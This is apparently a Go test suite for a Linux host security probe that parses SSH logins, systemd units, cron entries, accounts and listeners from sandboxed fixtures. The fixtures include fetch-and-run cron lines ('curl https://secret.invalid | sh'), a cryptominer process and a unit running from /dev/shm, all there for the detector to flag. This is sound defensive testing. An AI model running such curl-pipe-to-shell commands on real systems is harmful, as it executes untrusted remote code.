package linux

import (
	"bytes"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

const probeBoot = "11111111-2222-3333-4444-555555555555"

// Shell tests run the real filters against isolated tools, log directories,
// /etc and /proc stand-ins. They do not read host logs or account data.
type probeFixture struct {
	t    *testing.T
	root string
}

func (f probeFixture) put(name, data string) {
	f.t.Helper()
	p := filepath.Join(f.root, name)
	if err := os.MkdirAll(filepath.Dir(p), 0700); err != nil {
		f.t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(data), 0700); err != nil {
		f.t.Fatal(err)
	}
}

func newProbeFixture(t *testing.T) probeFixture {
	f := probeFixture{t, t.TempDir()}
	for tool, body := range map[string]string{
		"date": "echo '1735690200 +0000'",
		"sshd": "echo 'permitrootlogin no\npasswordauthentication yes\npermitemptypasswords no\nchange-me secret'",
		"journalctl": `echo '1735690130.056789 sshd-session[14]: Accepted publickey for pat from 2001:db8::1 port 4901 ssh2: ED25519 SHA256:secret
1735690110.000123 sshd[15]: Failed password for invalid user secret from 192.0.2.1 port 111 from ::ffff:192.0.2.23 port 4902 ssh2
1735690110.000120 sshd[15]: Invalid user secret from 192.0.2.23 port 4902
1735689220.000000 sshd[16]: Failed password for another from 192.0.2.22 port 1234 ssh2'`,
		"ps": `case "$*" in *exe*) echo ' 10 /tmp/secret
 11 /usr/bin/xmrig
 12 /usr/bin/secret';; *) echo '10 13
10 14';; esac`,
		"systemctl": `case "$*" in *list-unit-files*) echo 'app.service enabled enabled
foo.timer enabled-runtime disabled
db.service static -';; *) echo 'MainPID=10
Id=app.service
ActiveState=active
FragmentPath=/usr/lib/systemd/system/app.service

Id=db.service
MainPID=11
ActiveState=active
FragmentPath=/lib/systemd/system/db.service

MainPID=12
Id=bug.service
ActiveState=active
FragmentPath=/dev/shm/secret';; esac`,
		"getconf": "echo 100",
		"ss":      "echo 'tcp LISTEN 0 128 [::]:22 [::]:*\nudp UNCONN 0 0 127.0.0.1%lo:53 0.0.0.0:*'",
	} {
		f.put("bin/"+tool, "#!/bin/sh\n"+body+"\n")
	}
	for _, tool := range []string{"awk", "stat", "tail"} {
		path, err := exec.LookPath(tool)
		if err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(path, filepath.Join(f.root, "bin", tool)); err != nil {
			t.Fatal(err)
		}
	}
	f.put("proc/sys/kernel/random/boot_id", probeBoot+"\n")
	f.put("proc/uptime", "6140.5 0\n")
	f.put("proc/10/task/13/stat", "13 (secret ) test\n)) R 1 2 3 4 5 6 7 8 9 10 101 22 13 14 15 16 17 18 12345 321\n")
	f.put("etc/passwd", "root:x:0:0:secret:/root:/bin/bash\napp:secret:200:100::/:/usr/sbin/nologin\npat::1001:100:/home:/home/pat:/bin/bash\n")
	f.put("etc/shadow", "secret")
	f.put("etc/group", "root:secret:0:\nsudo:x:42:pat,app\ndocker:x:100:pat\nother:x:33:secret\n")
	f.put("etc/crontab", "# curl secret | sh\n* * * * * root /tmp/secret\n")
	f.put("etc/cron.d/daily", "@reboot root curl https://secret.invalid | sh\n")
	f.put("log/auth.log", "Dec 31 23:59:54 box sshd[7]: Accepted password for pat from 192.0.2.4 port 50 ssh2\n2025-01-01T10:08:00.00+10:00 box sshd-session[1]: Failed password for secret from 192.0.2.8 port 99 ssh2\n")
	return f
}

func (f probeFixture) run() ([]byte, ProbeSample) {
	f.t.Helper()
	plan, err := command(securityProbe).Prepare(22)
	if err != nil || plan.Access != Read || plan.Input != "" || plan.CacheTTL != 0 || command(securityProbe).IsPreflight() {
		f.t.Fatal("unsafe probe", err)
	}
	script := strings.NewReplacer("/usr/sbin:/usr/bin:/sbin:/bin", f.root+"/bin", "/var/log", f.root+"/log", "/etc", f.root+"/etc", "/proc", f.root+"/proc").Replace(plan.Script)
	if strings.Contains(script, "PATH=/usr/") || strings.Contains(script, " /etc") || strings.Contains(script, " /proc") || strings.Contains(script, " /var/log") {
		f.t.Fatal("unisolated script")
	}
	out, err := exec.CommandContext(f.t.Context(), "/bin/sh", "-c", script).Output()
	if err != nil {
		f.t.Fatal(err)
	}
	if bytes.Contains(out, []byte("secret")) {
		f.t.Fatal("raw private data in probe output")
	}
	sample, err := ProbeSecurity(&stub{data: string(out)})
	if err != nil {
		f.t.Fatal(err)
	}
	return out, sample
}

func TestProbeFiltersAndFormats(t *testing.T) {
	f := newProbeFixture(t)
	out, s := f.run()
	for _, status := range []Coverage{s.Logins.Status, s.Policy.Status, s.Units.Status, s.Enabled.Status, s.Threads.Status, s.Startup.Status, s.Accounts.Status, s.Groups.Status, s.Permissions.Status, s.Listeners.Status} {
		if status != Complete {
			t.Fatalf("unexpected coverage %s, fixture %q", status, out)
		}
	}
	if s.LogSource != "journal" || len(s.Logins.Items) != 2 || s.Logins.Items[0].IP != "192.0.2.23" || s.Logins.Items[0].User != "" ||
		!s.Logins.Items[1].Success || s.Logins.Items[1].User != "pat" || s.Logins.Items[1].At.Nanosecond() != 56789000 {
		t.Fatalf("unexpected logins %+v", s.Logins)
	}
	if len(s.Units.Items) != 3 || s.Units.Items[0].Location != "temporary" || s.Units.Items[1].Location != "miner" ||
		s.Units.Items[2].Location != "fragment" || len(s.Enabled.Items) != 2 {
		t.Fatal(s.Units, s.Enabled)
	}
	if s.Boot != probeBoot || s.Uptime != 6140.5 || s.TickRate != 100 || len(s.Threads.Items) != 1 ||
		s.Threads.Items[0] != (ThreadCounters{10, 13, 12345, 123}) {
		t.Fatal(s.Threads)
	}
	if s.StartupFiles != 2 || len(s.Startup.Items) != 2 || s.Startup.Items[1] != (StartupEvidence{"/etc/cron.d/daily", 1, "pipe"}) {
		t.Fatal(s.Startup)
	}
	if len(s.Accounts.Items) != 3 || s.Accounts.Items[1].Shell || !s.Accounts.Items[2].EmptyField || len(s.Permissions.Items) != 5 {
		t.Fatal(s.Accounts, s.Permissions)
	}
	if len(s.Groups.Items) != 5 || s.Groups.Items[3] != (GroupMember{"root", "root"}) || s.Groups.Items[4] != (GroupMember{"docker", "app"}) {
		t.Fatal("missing or duplicate primary group", s.Groups)
	}
	if len(s.Listeners.Items) != 2 || s.Listeners.Items[1].Address != "127.0.0.1:53" {
		t.Fatal(s.Listeners)
	}
	for _, data := range [][]byte{out[:len(out)-1], append(bytes.Clone(out), 0), bytes.Replace(out, []byte("units"), []byte("logins"), 1)} {
		if _, err := parseProbe(data); !errors.Is(err, ErrFormat) {
			t.Fatal("accepted invalid framing")
		}
	}
}

func TestProbeFallbackAndBlinds(t *testing.T) {
	f := newProbeFixture(t)
	f.put("bin/journalctl", "#!/bin/sh\necho '1735690130.000100 sshd[14]: Accepted password for aaa from 192.0.2.1 port 4901'\nexit 1\n")
	f.put("bin/sshd", "#!/bin/sh\necho 'permitrootlogin yes'\nexit 1\n")
	f.put("bin/systemctl", "#!/bin/sh\necho 'bad.service enabled enabled'\nexit 1\n")
	f.put("bin/ss", "#!/bin/sh\necho 'udp UNCONN 0 0 0.0.0.0:53 0.0.0.0:*'\nexit 1\n")
	_, s := f.run()
	if s.Policy.Status != Denied || s.Enabled.Status != Invalid || s.Units.Status != Invalid || s.Listeners.Status != Invalid ||
		len(s.Policy.Items)+len(s.Enabled.Items)+len(s.Listeners.Items) != 0 {
		t.Fatal("failed tool reported clean data")
	}
	if s.LogSource != "auth.log" || len(s.Logins.Items) != 2 || s.Logins.Items[0].At.Year() != 2024 ||
		s.Logins.Items[1].At.Hour() != 0 || s.Logins.Items[0].IP != "192.0.2.4" {
		t.Fatalf("log fallback %+v", s.Logins)
	}
	f.put("bin/journalctl", "#!/bin/sh\nexit 0")
	if err := os.Rename(filepath.Join(f.root, "log/auth.log"), filepath.Join(f.root, "log/other")); err != nil {
		t.Fatal(err)
	}
	_, s = f.run()
	if s.Logins.Status != Unverified {
		t.Fatal("empty journal without access verification", s.Logins)
	}
	if err := os.Symlink("other", filepath.Join(f.root, "log/auth.log")); err != nil {
		t.Fatal(err)
	}
	_, s = f.run()
	if s.Logins.Status != Denied || len(s.Logins.Items) > 0 {
		t.Fatal("followed symlink", s.Logins)
	}
}

func TestProbePartialAndWindow(t *testing.T) {
	var s ProbeSample
	s.parseLogins(probeSection{Complete, []byte("1735690200 +0000\njournal\n" +
		"1735689300.000000 Failed password - 192.0.2.4\n1735689299.999999 Accepted password root 192.0.2.4\n" +
		"1735690140.000000 Failed password ignored fe80::1%lo\n1735690410.000000 Accepted password foo 192.0.2.99\n")})
	if s.Logins.Status != Partial || len(s.Logins.Items) != 1 || s.Logins.Items[0].At != s.LogUntil.Add(-15*time.Minute) {
		t.Fatal(s.Logins)
	}
	if x := readEvidence(probeSection{Complete, []byte("fake\nfoo.service\nfoo.service\nbar.timer\nx.service\n")}, 2, false, parseEnabled); x.Status != Partial || len(x.Items) != 2 {
		t.Fatal(x)
	}
	if x := readEvidence(probeSection{Complete, nil}, 1, false, parseListener); x.Status != Complete {
		t.Fatal("no listeners is valid")
	}
	if x := readEvidence(probeSection{Complete, nil}, 1, true, parseAccount); x.Status != Invalid {
		t.Fatal("empty user list")
	}
	for _, v := range []string{"telnet 0.0.0.0:80", "udp 192.0.2.3:0", "tcp *:x", "tcp bad:9000", "tcp 127.0.0.1:99999"} {
		if _, _, ok := parseListener(strings.Fields(v)); ok {
			t.Fatal("bad listener", v)
		}
	}
}

func TestLoginFileBoundsAndCoverage(t *testing.T) {
	f := newProbeFixture(t)
	f.put("bin/journalctl", "#!/bin/sh\nexit 0\n")
	success := "Jan  1 00:09:10 box sshd[7]: Accepted password for pat from 192.0.2.4 port 50 ssh2"
	for _, tc := range []struct {
		name, data string
		want       Coverage
		count      int
	}{
		{"empty file", "", Unverified, 0},
		{"unrelated rows", "Jan  1 00:09:22 box other[7]: secret\n", Unverified, 0},
		{"old tail covers window", strings.Repeat("Dec 31 23:40:00 box other[1]: secret\n", 1100) + success + "\n", Complete, 1},
		{"busy tail omits part of window", strings.Repeat("Jan  1 00:01:00 box other[1]: secret\n", 1100) + success, Partial, 1},
		{"large entry and unterminated last row", strings.Repeat("secret", 360000) + "\n" + success, Partial, 1},
		{"unrecognized date", "secret box sshd[7]: Accepted password for pat from 192.0.2.4 port 50 ssh2\n", Partial, 0},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f.put("log/auth.log", tc.data)
			out, s := f.run()
			if s.Logins.Status != tc.want || len(s.Logins.Items) != tc.count || len(out) > 4096 {
				t.Fatalf("coverage %v, events %d, bytes %d", s.Logins.Status, len(s.Logins.Items), len(out))
			}
		})
	}
	for _, stamp := range []string{"1735690200 +1460", "1735690200 +0360", "1735690200 +1500", "1735690200 -1430", "1735690200 Z", "NaN +0000"} {
		var s ProbeSample
		s.parseLogins(probeSection{Complete, []byte(stamp + "\njournal\n")})
		if s.Logins.Status != Invalid {
			t.Fatal("accepted invalid clock", stamp)
		}
	}
}

func TestGroupAndCoreFileVisibility(t *testing.T) {
	f := newProbeFixture(t)
	f.put("etc/passwd", "pat:x:100:100::/:/bin/bash\n")
	f.put("etc/group", "sudo:secret:42:pat\nwheel:x:77:invalid/name\n")
	if err := os.Rename(filepath.Join(f.root, "etc/shadow"), filepath.Join(f.root, "etc/other")); err != nil {
		t.Fatal(err)
	}
	_, s := f.run()
	if s.Groups.Status != Partial || len(s.Groups.Items) != 1 || s.Accounts.Status != Partial || s.Permissions.Status != Partial {
		t.Fatal("incomplete core files treated as complete")
	}
	if err := os.Rename(filepath.Join(f.root, "etc/group"), filepath.Join(f.root, "etc/stored")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("stored", filepath.Join(f.root, "etc/group")); err != nil {
		t.Fatal(err)
	}
	_, s = f.run()
	if s.Groups.Status != Denied || len(s.Groups.Items) != 0 {
		t.Fatal("followed group symlink")
	}
}

func TestStartupLimitSpansFiles(t *testing.T) {
	f := newProbeFixture(t)
	for _, name := range []string{"a", "b", "c"} {
		f.put("etc/cron.d/"+name, strings.Repeat("@reboot root /tmp/secret\n", 90))
	}
	out, s := f.run()
	if s.Startup.Status != Partial || len(s.Startup.Items) != 128 || s.StartupFiles != 5 || s.Logins.Status != Complete || s.Listeners.Status != Complete {
		t.Fatal("startup overflow disturbed independent sections", s.Startup.Status, s.StartupFiles)
	}
	if bytes.Count(out, []byte(" temporary\n")) != 129 { // 128 startup hits and one service
		t.Fatal("per-file cap multiplied by file count")
	}
	calls := 0
	rows := readEvidence(probeSection{Complete, bytes.Repeat([]byte("bad\n"), 500000)}, 3, false, func([]string) (string, string, bool) {
		calls++
		return "", "", false
	})
	if rows.Status != Invalid || calls > 32 {
		t.Fatal("unbounded invalid row processing", calls)
	}
}
